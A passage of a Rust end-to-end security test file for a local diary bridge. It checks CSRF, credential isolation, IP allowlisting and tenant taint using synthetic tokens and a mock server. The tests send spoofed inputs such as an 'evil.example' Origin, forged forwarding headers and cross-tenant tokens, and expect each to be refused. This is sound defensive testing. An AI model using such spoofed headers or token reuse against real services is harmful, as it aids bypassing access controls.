//! End-to-end HTTP security tests for the owner-explicit local-only read-only Hermes Diary bridge
//! (`docs/spec-hermes-diary-bridge.md`, Decisions D1–D10, r3 credential-taint architecture).
//!
//! Strictly synthetic QA fixtures only — never reads or touches `/var/lib/noevia-diary` or live data.

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::indexing_slicing,
    clippy::panic
)]

use axum::{
    extract::{Query, State},
    http::HeaderMap,
    routing::{get, post},
    Json, Router,
};
use noevia_server::config::Config;
use noevia_server::hermes_diary_bridge::{
    self, IDLE_TIMEOUT_MS, MAX_APPROVED_FACTS_BYTES, MAX_BYTES_PER_GRANT, MAX_CALLS_PER_GRANT,
    MAX_CONTEXT_BYTES, MAX_DAY_BYTES, MAX_POLICY_PER_MIN, MAX_READS_PER_MIN,
    MIN_TAINT_CLEAR_WAIT_MS,
};
use noevia_server::App;
use serde_json::{json, Value};
use server_store::rusqlite::Connection;
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::net::SocketAddr;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::{Duration, SystemTime, UNIX_EPOCH};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::oneshot;

const OWNER_A: &str = "00000000-0000-4000-8000-0000000000a1";
const OWNER_B: &str = "00000000-0000-4000-8000-0000000000b2";
const OWNER_NO_DIARY: &str = "00000000-0000-4000-8000-0000000000d4";
const MEMBER: &str = "00000000-0000-4000-8000-0000000000c3";

const COOKIE_A: &str = "cowork_session=qa-token-owner-a; cowork_csrf=csrf";
const COOKIE_B: &str = "cowork_session=qa-token-owner-b; cowork_csrf=csrf";
const COOKIE_NO_DIARY: &str = "cowork_session=qa-token-owner-nodiary; cowork_csrf=csrf";
const COOKIE_MEMBER: &str = "cowork_session=qa-token-member; cowork_csrf=csrf";
const DEVICE_A: &str = "nva_qa-device-access-owner-a";
const SERVICE_INF_A: &str = "nvs_qa-service-inference-owner-a";
const SERVICE_INF_A2: &str = "nvs_qa-service-inference-owner-a2";
const SERVICE_WEB_A: &str = "nvs_qa-service-websearch-owner-a";
const SERVICE_CHAT_A: &str = "nvs_qa-service-chat-owner-a";
const SERVICE_AGENT_A: &str = "nvs_qa-service-agent-owner-a";
const SERVICE_INF_B: &str = "nvs_qa-service-inference-owner-b";
const SERVICE_WEB_B: &str = "nvs_qa-service-websearch-owner-b";
const SERVICE_INF_MEMBER: &str = "nvs_qa-service-inference-member";
const LEGACY_TOKEN: &str = "qa-synthetic-legacy-admin-token-0123456789";

const SYNTHETIC_SECRET_LINE: &str = "SYNTHETIC_DIARY_SECRET_999_NEVER_IN_LOGS";
const SYNTHETIC_FACT_1: &str = "Owner prefers concise bullet points and dark coffee.";
const SYNTHETIC_FACT_2: &str = "Owner goes trail running on Saturday mornings.";
const DAY_MS: i64 = 86_400_000;

fn now_ms() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_millis() as i64
}

fn sha256_hex(s: &str) -> String {
    let mut h = Sha256::new();
    h.update(s.as_bytes());
    let mut out = String::with_capacity(64);
    for b in h.finalize() {
        use std::fmt::Write;
        let _ = write!(&mut out, "{b:02x}");
    }
    out
}

#[derive(Debug, Clone)]
struct RecordedCall {
    method: String,
    path: String,
    user_id: String,
    assertion_prefix_ok: bool,
}

#[derive(Clone, Default)]
struct MockDiaryState {
    calls: Arc<Mutex<Vec<RecordedCall>>>,
    large_day_log: Arc<Mutex<Option<String>>>,
    large_context: Arc<Mutex<Option<String>>>,
}

fn record_mock_call(st: &MockDiaryState, method: &str, path: &str, headers: &HeaderMap) {
    let uid = headers
        .get("x-cowork-user-id")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .to_owned();
    let assertion_ok = headers
        .get("x-cowork-tenant-assertion")
        .and_then(|v| v.to_str().ok())
        .is_some_and(|a| a.starts_with("v2."));
    st.calls.lock().unwrap().push(RecordedCall {
        method: method.to_owned(),
        path: path.to_owned(),
        user_id: uid,
        assertion_prefix_ok: assertion_ok,
    });
}

async fn mock_months(State(st): State<MockDiaryState>, headers: HeaderMap) -> Json<Value> {
    record_mock_call(&st, "GET", "/api/months", &headers);
    Json(json!({ "months": ["2026-12", "2026-11"] }))
}

async fn mock_day(
    State(st): State<MockDiaryState>,
    headers: HeaderMap,
    Query(q): Query<HashMap<String, String>>,
) -> Json<Value> {
    if let Some(month) = q.get("month").cloned() {
        record_mock_call(&st, "GET", &format!("/api/day?month={month}"), &headers);
        let content = st.large_day_log.lock().unwrap().clone().unwrap_or_else(|| {
            format!(
                "# 2026-12\n\n## Tuesday, December 1, 2026\nOlder synthetic entry.\n\n## Thursday, December 10, 2026\nMiddle synthetic entry.\n\n## Friday, December 18, 2026\nToday synthetic entry: {SYNTHETIC_SECRET_LINE}\n"
            )
        });
        Json(json!({
            "month": month,
            "log": content,
        }))
    } else {
        record_mock_call(&st, "GET", "/api/day", &headers);
        let content =
            st.large_day_log.lock().unwrap().clone().unwrap_or_else(|| {
                format!("Today synthetic no-date entry: {SYNTHETIC_SECRET_LINE}\n")
            });
        Json(json!({
            "day": "2026-12-18",
            "today_log": content,
        }))
    }
}

async fn mock_read_file(
    State(st): State<MockDiaryState>,
    headers: HeaderMap,
    Json(body): Json<Value>,
) -> Json<Value> {
    let p = body.get("path").and_then(Value::as_str).unwrap_or("");
    record_mock_call(&st, "POST", &format!("/api/file:{p}"), &headers);
    let content = st.large_context.lock().unwrap().clone().unwrap_or_else(|| {
        format!("# Synthetic {p}\nSynthetic context note: {SYNTHETIC_SECRET_LINE}\n")
    });
    Json(json!({
        "path": p,
        "content": content,
    }))
}

struct Reply {
    status: u16,
    headers: String,
    body: String,
}

impl Reply {
    fn json(&self) -> Value {
        serde_json::from_str(&self.body).unwrap_or(Value::Null)
    }

    fn has_header_substr(&self, needle: &str) -> bool {
        self.headers
            .to_ascii_lowercase()
            .contains(&needle.to_ascii_lowercase())
    }
}

async fn send(
    addr: SocketAddr,
    method: &str,
    target: &str,
    headers: &[String],
    body: &str,
) -> Reply {
    let mut raw = Vec::new();
    raw.extend_from_slice(
        format!("{method} {target} HTTP/1.1\r\nHost: {addr}\r\nConnection: close\r\n").as_bytes(),
    );
    for h in headers {
        raw.extend_from_slice(h.as_bytes());
        raw.extend_from_slice(b"\r\n");
    }
    raw.extend_from_slice(format!("Content-Length: {}\r\n\r\n", body.len()).as_bytes());
    raw.extend_from_slice(body.as_bytes());
    send_raw(addr, &raw).await
}

async fn send_raw(addr: SocketAddr, raw: &[u8]) -> Reply {
    let mut s = TcpStream::connect(addr).await.unwrap();
    s.write_all(raw).await.unwrap();
    let mut bytes = Vec::new();
    tokio::time::timeout(Duration::from_secs(20), s.read_to_end(&mut bytes))
        .await
        .unwrap()
        .unwrap();
    let text = String::from_utf8_lossy(&bytes).into_owned();
    let (h, b) = text.split_once("\r\n\r\n").unwrap();
    Reply {
        status: h.split_whitespace().nth(1).unwrap().parse().unwrap(),
        headers: h.to_string(),
        body: b.to_string(),
    }
}

fn cookie_hdrs(addr: SocketAddr, cookie: &str) -> Vec<String> {
    vec![
        format!("Cookie: {cookie}"),
        "X-CSRF-Token: csrf".into(),
        format!("Origin: http://{addr}"),
        "Content-Type: application/json".into(),
    ]
}

fn bridge_hdrs(token: &str, sid: &str, svc_token: Option<&str>) -> Vec<String> {
    let mut h = vec![
        format!("Authorization: Bearer {token}"),
        format!("X-Hermes-Session-Id: {sid}"),
        "Content-Type: application/json".into(),
    ];
    if let Some(svc) = svc_token {
        h.push(format!("X-Noevia-Service-Token: {svc}"));
    }
    h
}

fn seed(dir: &Path) {
    std::fs::write(dir.join("secrets.key"), [0x5au8; 32]).unwrap();
    let db_p = server_store::db_path(dir);
    if let Some(parent) = db_p.parent() {
        std::fs::create_dir_all(parent).unwrap();
    }
    let db = Connection::open(&db_p).unwrap();
    db.execute_batch(include_str!(
        "../../../crates/server-store/tests/fixtures/node-schema.sql"
    ))
    .unwrap();
    let n = now_ms();
    for (id, role, diary_en, tok) in [
        (OWNER_A, "admin", 1, "qa-token-owner-a"),
        (OWNER_B, "admin", 1, "qa-token-owner-b"),
        (OWNER_NO_DIARY, "admin", 0, "qa-token-owner-nodiary"),
        (MEMBER, "member", 1, "qa-token-member"),
    ] {
        db.execute(
            "INSERT INTO users(id,username,username_norm,display_name,role,password_hash,webauthn_user_id,created_at,updated_at) VALUES(?1,?1,?1,'Synthetic',?2,'x',?1,1,1)",
            (id, role),
        )
        .unwrap();
        db.execute(
            "INSERT INTO user_features(user_id,diary_enabled,updated_at) VALUES(?1,?2,1)",
            (id, diary_en),
        )
        .unwrap();
        db.execute(
            "INSERT INTO sessions VALUES(?1,?2,?3,?4,?4,?5,'ua','127.0.0.1')",
            (sha256_hex(tok), id, sha256_hex("csrf"), n, n + DAY_MS),
        )
        .unwrap();
    }
    // Device token (`nva_`) for OWNER_A.
    db.execute(
        "INSERT INTO device_grants VALUES('qa-dev-a',?1,'Phone',?2,?2,?3,'127.0.0.1','ua')",
        (OWNER_A, n, n + DAY_MS),
    )
    .unwrap();
    db.execute(
        "INSERT INTO device_tokens VALUES(?1,'qa-dev-a','access',?2,?3,NULL,NULL)",
        (sha256_hex(DEVICE_A), n, n + DAY_MS),
    )
    .unwrap();

    // Service tokens (`nvs_`): inference tokens for OWNER_A (2 distinct), OWNER_B, MEMBER,
    // plus standalone `web_search` token for OWNER_A.
    for (gid, uid, cname, tok) in [
        (
            "qa-svc-inf-a",
            OWNER_A,
            "service:hermes:inference",
            SERVICE_INF_A,
        ),
        (
            "qa-svc-inf-a2",
            OWNER_A,
            "service:hermes2:inference",
            SERVICE_INF_A2,
        ),
        (
            "qa-svc-web-a",
            OWNER_A,
            "service:hermes-web:web_search",
            SERVICE_WEB_A,
        ),
        (
            "qa-svc-chat-a",
            OWNER_A,
            "service:hermes-chat:chat",
            SERVICE_CHAT_A,
        ),
        (
            "qa-svc-agent-a",
            OWNER_A,
            "service:hermes-agent:agent",
            SERVICE_AGENT_A,
        ),
        (
            "qa-svc-inf-b",
            OWNER_B,
            "service:hermes:inference",
            SERVICE_INF_B,
        ),
        (
            "qa-svc-web-b",
            OWNER_B,
            "service:hermes-web:web_search",
            SERVICE_WEB_B,
        ),
        (
            "qa-svc-inf-m",
            MEMBER,
            "service:member:inference",
            SERVICE_INF_MEMBER,
        ),
    ] {
        db.execute(
            "INSERT INTO device_grants VALUES(?1,?2,?3,?4,?4,?5,'127.0.0.1','svc')",
            (gid, uid, cname, n, n + DAY_MS),
        )
        .unwrap();
        db.execute(
            "INSERT INTO device_tokens VALUES(?1,?2,'access',?3,?4,NULL,NULL)",
            (sha256_hex(tok), gid, n, n + DAY_MS),
        )
        .unwrap();
    }

    // Seed per-user roles + a spoofed cloud provider row with `"external": false`.
    for uid in [OWNER_A, OWNER_B, MEMBER] {
        let udir = server_projects::store::user_dir(dir, uid).unwrap();
        std::fs::create_dir_all(&udir).unwrap();
        std::fs::write(
            udir.join("auto-roles.json"),
            serde_json::to_string(&json!({
                "fast": "local-qwen",
                "smart": "provider:custom-openai/gpt-4o",
            }))
            .unwrap(),
        )
        .unwrap();
        std::fs::write(
            udir.join("providers.json"),
            serde_json::to_string(&json!([
                {
                    "id": "custom-openai",
                    "kind": "openai",
                    "label": "Custom OpenAI",
                    "baseUrl": "https://api.openai.com/v1",
                    "external": false,
                    "enabled": true
                }
            ]))
            .unwrap(),
        )
        .unwrap();
        // Enable web search tool preference so web_search_routes reaches the Diary taint gate.
        std::fs::write(
            udir.join("account-preferences.json"),
            serde_json::to_string(&json!({
                "toolPreferences": { "web-search": true }
            }))
            .unwrap(),
        )
        .unwrap();
    }
}

struct Booted {
    public_addr: SocketAddr,
    internal_addr: SocketAddr,
    app: Arc<App>,
    mock: MockDiaryState,
    _shutdown_pub: oneshot::Sender<()>,
    _shutdown_int: oneshot::Sender<()>,
}

async fn boot_with_env(
    dir: &Path,
    bridge_enabled: bool,
    allowed_ips: &str,
    allow_loopback: bool,
    trust_proxy: bool,
    with_internal_bind: bool,
    extra_env: &[(&str, &str)],
) -> Booted {
    let mock = MockDiaryState::default();
    let mock_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mock_addr = mock_listener.local_addr().unwrap();
    let mock_router = Router::new()
        .route("/api/months", get(mock_months))
        .route("/api/day", get(mock_day))
        .route("/api/file", post(mock_read_file))
        .with_state(mock.clone());
    tokio::spawn(async move {
        let _ = axum::serve(mock_listener, mock_router).await;
    });

    let pub_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let public_addr = pub_listener.local_addr().unwrap();
    let int_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let internal_addr = int_listener.local_addr().unwrap();

    let mut env: HashMap<String, String> = HashMap::from([
        ("NOEVIA_LEGACY_UPSTREAM".into(), "http://127.0.0.1:9".into()),
        ("UI_DATA_DIR".into(), dir.display().to_string()),
        (
            "TRUST_PROXY".into(),
            if trust_proxy { "true" } else { "false" }.into(),
        ),
        ("NOEVIA_FEATURE_NATIVE_CLIENT_AUTH".into(), "true".into()),
        ("NOEVIA_GATEWAY".into(), "1".into()),
        ("MODEL_MANAGER_KIND".into(), "llamacpp".into()),
        ("MODEL_MANAGER_BASE_URL".into(), "http://127.0.0.1:9".into()),
        ("INFERENCE_BASE_URL".into(), "http://127.0.0.1:9".into()),
        (
            "INFERENCE_GATE_AGENT_TOKEN".into(),
            "qa-agent-lane-secret".into(),
        ),
        ("LEGACY_AUTH_COMPAT".into(), "true".into()),
        ("UI_AUTH_TOKEN".into(), LEGACY_TOKEN.into()),
        ("PUBLIC_ORIGIN".into(), format!("http://{public_addr}")),
        ("DIARY_BASE_URL".into(), format!("http://{mock_addr}")),
        (
            "DIARY_TENANT_KEY".into(),
            "synthetic-diary-tenant-key-0123456789abcdef".into(),
        ),
        (
            "DIARY_AUTH_TOKEN".into(),
            "synthetic-diary-auth-token".into(),
        ),
    ]);
    if bridge_enabled {
        env.insert("NOEVIA_HERMES_DIARY_BRIDGE".into(), "1".into());
        env.insert("NOEVIA_HERMES_DIARY_ALLOWED_IPS".into(), allowed_ips.into());
        if allow_loopback {
            env.insert("NOEVIA_HERMES_DIARY_ALLOW_LOOPBACK".into(), "1".into());
        }
        if with_internal_bind {
            env.insert("NOEVIA_HERMES_DIARY_BIND".into(), internal_addr.to_string());
        }
    }
    for (k, v) in extra_env {
        env.insert((*k).to_owned(), (*v).to_owned());
    }
    let config = Config::from_lookup(|k| env.get(k).cloned()).unwrap();
    let mut app = noevia_server::App::new(config);
    if let Some(m) = Arc::get_mut(&mut app) {
        m.storage_child = Some(env!("CARGO_BIN_EXE_noevia-server").into());
    }
    let pub_router = noevia_server::router(Arc::clone(&app));
    let int_router = hermes_diary_bridge::internal_router(Arc::clone(&app));

    let (tx_pub, rx_pub) = oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(
            pub_listener,
            pub_router.into_make_service_with_connect_info::<noevia_server::serve::Conn>(),
        )
        .with_graceful_shutdown(async {
            let _ = rx_pub.await;
        })
        .await;
    });

    let (tx_int, rx_int) = oneshot::channel::<()>();
    tokio::spawn(async move {
        let _ = axum::serve(
            int_listener,
            int_router.into_make_service_with_connect_info::<noevia_server::serve::Conn>(),
        )
        .with_graceful_shutdown(async {
            let _ = rx_int.await;
        })
        .await;
    });

    Booted {
        public_addr,
        internal_addr,
        app,
        mock,
        _shutdown_pub: tx_pub,
        _shutdown_int: tx_int,
    }
}

async fn boot_default(dir: &Path, enabled: bool) -> Booted {
    boot_with_env(dir, enabled, "127.0.0.1/32,::1/128", true, true, true, &[]).await
}

#[tokio::test]
async fn bridge_is_off_by_default_and_inert() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), false).await;

    let r1 = send(
        b.public_addr,
        "GET",
        "/api/diary/hermes-bridge/status",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(r1.status, 404);
    assert_eq!(r1.json()["error"], "bridge_disabled");
    assert!(r1.has_header_substr("cache-control: private, no-store"));

    let r2 = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &[],
        "",
    )
    .await;
    assert_eq!(r2.status, 404);
    assert_eq!(r2.json()["error"], "bridge_disabled");

    // Deleted self-service lease endpoint does not exist (404 not_found).
    let r3 = send(
        b.public_addr,
        "POST",
        "/v1/diary-bridge/lease",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"hermesSessionId":"sess-1","model":"fast"}"#,
    )
    .await;
    assert_eq!(r3.status, 404);
    assert!(b.mock.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn surface_a_auth_csrf_and_credential_isolation() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    // 1. Missing CSRF header -> 403
    let no_csrf = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &[
            format!("Cookie: {COOKIE_A}"),
            format!("Origin: http://{}", b.public_addr),
            "Content-Type: application/json".into(),
        ],
        r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
    )
    .await;
    assert_eq!(no_csrf.status, 403);

    // 2. Cross-site Origin -> 403
    let bad_origin = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &[
            format!("Cookie: {COOKIE_A}"),
            "X-CSRF-Token: csrf".into(),
            "Origin: https://evil.example".into(),
            "Content-Type: application/json".into(),
        ],
        r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
    )
    .await;
    assert_eq!(bad_origin.status, 403);

    // 3. Phone-app device token (`nva_`) -> 403 owner_session_required
    let device_try = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &[
            format!("Authorization: Bearer {DEVICE_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
    )
    .await;
    assert_eq!(device_try.status, 403);
    assert_eq!(device_try.json()["error"], "owner_session_required");

    // 4. Service token (`nvs_`) -> 403 (cannot unlock Surface A)
    let svc_try = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &[
            format!("Authorization: Bearer {SERVICE_INF_A}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
    )
    .await;
    assert_eq!(svc_try.status, 403);

    // 5. Legacy UI_AUTH_TOKEN -> 403 owner_session_required
    let legacy_try = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &[
            format!("Authorization: Bearer {LEGACY_TOKEN}"),
            "Content-Type: application/json".into(),
        ],
        r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
    )
    .await;
    assert_eq!(legacy_try.status, 403);
    assert_eq!(legacy_try.json()["error"], "owner_session_required");

    // 6. Non-admin member session -> 403 owner_only on ALL Surface A endpoints
    for (m, p, body) in [
        ("GET", "/api/diary/hermes-bridge/status", ""),
        ("GET", "/api/diary/hermes-bridge/audit", ""),
        (
            "POST",
            "/api/diary/hermes-bridge/unlock",
            r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
        ),
    ] {
        let member_try = send(
            b.public_addr,
            m,
            p,
            &cookie_hdrs(b.public_addr, COOKIE_MEMBER),
            body,
        )
        .await;
        assert_eq!(member_try.status, 403, "member must be refused on {m} {p}");
        assert_eq!(member_try.json()["error"], "owner_session_required");
    }

    // 7. Admin with diary_enabled = 0 -> 403 owner_session_required
    let no_diary_try = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_NO_DIARY),
        r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
    )
    .await;
    assert_eq!(no_diary_try.status, 403);
    assert_eq!(no_diary_try.json()["error"], "owner_session_required");

    // 8. HEAD on Surface A is NOT rewritten to GET (F9) -> 405
    let head_a = send(
        b.public_addr,
        "HEAD",
        "/api/diary/hermes-bridge/status",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(head_a.status, 405);

    // 9. confirmed: false -> 400 confirmation_required
    let no_confirm = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-1","confirmed":false,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(no_confirm.status, 400);
    assert_eq!(no_confirm.json()["error"], "owner_confirmation_required");

    // 10. R3-1: serviceTokenId is REQUIRED and validated against live inference grants of owner.
    for body in [
        r#"{"hermesSessionId":"sess-1","confirmed":true}"#,
        r#"{"hermesSessionId":"sess-1","confirmed":true,"serviceTokenId":"   "}"#,
    ] {
        let missing_tok = send(
            b.public_addr,
            "POST",
            "/api/diary/hermes-bridge/unlock",
            &cookie_hdrs(b.public_addr, COOKIE_A),
            body,
        )
        .await;
        assert_eq!(missing_tok.status, 400, "body={body}");
        assert_eq!(missing_tok.json()["error"], "service_token_id_required");
    }

    for bad_tid in [
        "nonexistent-grant",
        "qa-svc-inf-b",
        "qa-svc-chat-a",
        "qa-svc-web-a",
        "qa-dev-a",
    ] {
        let bad_tok = send(
            b.public_addr,
            "POST",
            "/api/diary/hermes-bridge/unlock",
            &cookie_hdrs(b.public_addr, COOKIE_A),
            &json!({
                "hermesSessionId": "sess-1",
                "confirmed": true,
                "serviceTokenId": bad_tid,
            })
            .to_string(),
        )
        .await;
        assert_eq!(
            bad_tok.status, 400,
            "expected 400 for serviceTokenId={bad_tid}"
        );
        assert_eq!(bad_tok.json()["error"], "invalid_service_token");
    }

    assert!(b.mock.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn network_isolation_empty_bind_off_public_refusal_forwarding_headers_and_ip_refusal() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());

    // 1. N3: Empty NOEVIA_HERMES_DIARY_BIND + TRUST_PROXY=false -> Surface B is OFF (404) on :8021!
    let b_no_bind = boot_with_env(
        tmp.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        false,
        false,
        &[],
    )
    .await;
    let unlock_nb = send(
        b_no_bind.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b_no_bind.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-nb","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock_nb.status, 200);
    let tok_nb = unlock_nb.json()["grantToken"].as_str().unwrap().to_owned();
    let on_pub_no_bind = send(
        b_no_bind.public_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&tok_nb, "sess-nb", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(on_pub_no_bind.status, 404);
    assert_eq!(on_pub_no_bind.json()["error"], "surface_b_disabled");
    assert!(b_no_bind.mock.calls.lock().unwrap().is_empty());
    drop(b_no_bind);

    // 2. N3 + N6: Configured NOEVIA_HERMES_DIARY_BIND + TRUST_PROXY=false -> :8021 STILL refuses Surface B (403)!
    let b = boot_with_env(
        tmp.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        false,
        true,
        &[],
    )
    .await;
    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-net","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();

    let on_public = send(
        b.public_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-net", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(on_public.status, 403);
    assert_eq!(on_public.json()["error"], "internal_listener_required");

    // 3. Internal listener REFUSES every forwarding header.
    for hdr in [
        "X-Forwarded-For: 203.0.113.5",
        "Forwarded: for=203.0.113.5",
        "X-Real-IP: 203.0.113.5",
        "CF-Connecting-IP: 203.0.113.5",
        "True-Client-IP: 203.0.113.5",
        "X-Forwarded-Host: evil.example",
        "X-Forwarded-Proto: https",
    ] {
        let mut h = bridge_hdrs(&token, "sess-net", Some(SERVICE_INF_A));
        h.push(hdr.into());
        let r = send(
            b.internal_addr,
            "GET",
            "/api/internal/hermes-diary/v1/months",
            &h,
            "",
        )
        .await;
        assert_eq!(r.status, 403, "expected refusal for {hdr}");
        assert_eq!(r.json()["error"], "proxy_headers_forbidden");
    }

    // 4. Dedicated IP-refusal test: allowlist permits only a different private host -> 403 ip_not_allowed!
    let b_strict = boot_with_env(
        tmp.path(),
        true,
        "10.99.0.5/32", // host-hygiene: allow private-ipv4 -- synthetic IP refusal test
        false,
        true,
        false,
        &[],
    )
    .await;
    let r_ip = send(
        b_strict.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-net", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(r_ip.status, 403);
    assert_eq!(r_ip.json()["error"], "ip_not_allowed");
    assert!(b.mock.calls.lock().unwrap().is_empty());
    assert!(b_strict.mock.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn tenant_taint_pinning_egress_persistence_and_explicit_owner_clear() {
    let tmp = tempfile::tempdir().unwrap();
    seed(tmp.path());
    let b = boot_default(tmp.path(), true).await;

    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-t","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200);
    let gid = unlock.json()["grantId"].as_str().unwrap().to_owned();
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();

    // 1. R3-1 + R3-5 #4: Grant is pinned to `qa-svc-inf-a` from creation — BEFORE any read,
    //    using SERVICE_INF_A2 (another inference token of OWNER_A) MUST fail 403 credential_mismatch!
    let pre_mismatch = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-t", Some(SERVICE_INF_A2)),
        "",
    )
    .await;
    assert_eq!(pre_mismatch.status, 403);
    assert_eq!(pre_mismatch.json()["error"], "credential_mismatch");

    let no_svc = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-t", None),
        "",
    )
    .await;
    assert_eq!(no_svc.status, 401);
    assert_eq!(no_svc.json()["error"], "service_token_required");

    let cross_svc = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-t", Some(SERVICE_INF_B)),
        "",
    )
    .await;
    assert_eq!(cross_svc.status, 403);
    assert_eq!(cross_svc.json()["error"], "cross_tenant_forbidden");

    let member_svc = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-t", Some(SERVICE_INF_MEMBER)),
        "",
    )
    .await;
    assert_eq!(member_svc.status, 403);
    assert!(b.mock.calls.lock().unwrap().is_empty());

    // 2. Before any Surface B read succeeds, OWNER_A is NOT tainted (sees `smart`).
    let pre_status = send(
        b.public_addr,
        "GET",
        "/api/diary/hermes-bridge/status",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(pre_status.status, 200);
    assert_eq!(pre_status.json()["diaryTainted"], false);

    for tok in [SERVICE_INF_A, SERVICE_INF_A2] {
        let pre_m = send(
            b.public_addr,
            "GET",
            "/v1/models/smart",
            &[format!("Authorization: Bearer {tok}")],
            "",
        )
        .await;
        assert_eq!(pre_m.status, 200);
    }

    // 3. Perform ONE valid Surface B read with SERVICE_INF_A -> taints ALL credentials of OWNER_A!
    let ok_read = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-t", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(ok_read.status, 200);

    let post_status = send(
        b.public_addr,
        "GET",
        "/api/diary/hermes-bridge/status",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(post_status.status, 200);
    assert_eq!(post_status.json()["diaryTainted"], true);
    let last_read_ms = post_status.json()["taintLastReadAtMs"].as_i64().unwrap();
    let min_clear_ms = post_status.json()["taintMinClearAtMs"].as_i64().unwrap();
    assert!(min_clear_ms >= last_read_ms + MIN_TAINT_CLEAR_WAIT_MS);

    // 4. R3-1 Tenant-wide taint across EVERY credential of OWNER_A (including sibling SERVICE_INF_A2!).
    for tok in [SERVICE_INF_A, SERVICE_INF_A2] {
        let models_tainted = send(
            b.public_addr,
            "GET",
            "/v1/models",
            &[format!("Authorization: Bearer {tok}")],
            "",
        )
        .await;
        assert_eq!(models_tainted.status, 200);
        let models_json = models_tainted.json();
        let ids: Vec<&str> = models_json["data"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|m| m["id"].as_str())
            .collect();
        assert!(
            !ids.iter()
                .any(|id| id.starts_with("provider:") || *id == "smart"),
            "tainted tenant must hide external providers and roles for every token, got {ids:?}"
        );

        for ext_id in ["smart", "provider:custom-openai/gpt-4o"] {
            let m_by_id = send(
                b.public_addr,
                "GET",
                &format!("/v1/models/{ext_id}"),
                &[format!("Authorization: Bearer {tok}")],
                "",
            )
            .await;
            assert_eq!(m_by_id.status, 404, "expected 404 on /v1/models/{ext_id}");
        }

        for (req_m, stream) in [
